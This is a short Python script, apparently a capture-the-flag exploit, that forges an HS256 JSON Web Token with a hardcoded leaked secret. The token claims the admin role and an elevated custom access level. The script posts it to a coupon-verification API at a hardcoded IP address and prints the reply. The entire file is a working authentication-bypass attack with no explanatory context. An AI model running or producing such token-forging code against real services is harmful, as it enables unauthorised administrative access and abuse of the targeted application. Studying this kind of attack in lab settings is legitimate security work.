import base64
import json
import hmac
import hashlib
import time
import requests

BASE = "http://161.35.29.130:5001"
SECRET = b"v3ry_fr13ndly_s3cr3t_k3y"

def b64url(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=")

def sign_jwt(payload, secret):
    header = {"alg": "HS256", "typ": "JWT"}
    header_b64 = b64url(json.dumps(header, separators=(",", ":")).encode())
    payload_b64 = b64url(json.dumps(payload, separators=(",", ":")).encode())
    message = header_b64 + b"." + payload_b64
    signature = b64url(hmac.new(secret, message, hashlib.sha256).digest())
    return (message + b"." + signature).decode()

now = int(time.time())
payload = {
    "sub": "admin",
    "role": "admin",
    "mi9chada-access-level": 9,
    "iat": now,
    "exp": now + 7200
}

token = sign_jwt(payload, SECRET)

response = requests.post(
    f"{BASE}/api/coupon/verify",
    headers={
        "Authorization": f"Bearer {token}",
        "Content-Type": "application/json",
    },
    json={"timestamp": 1774137600},
)

print(response.text)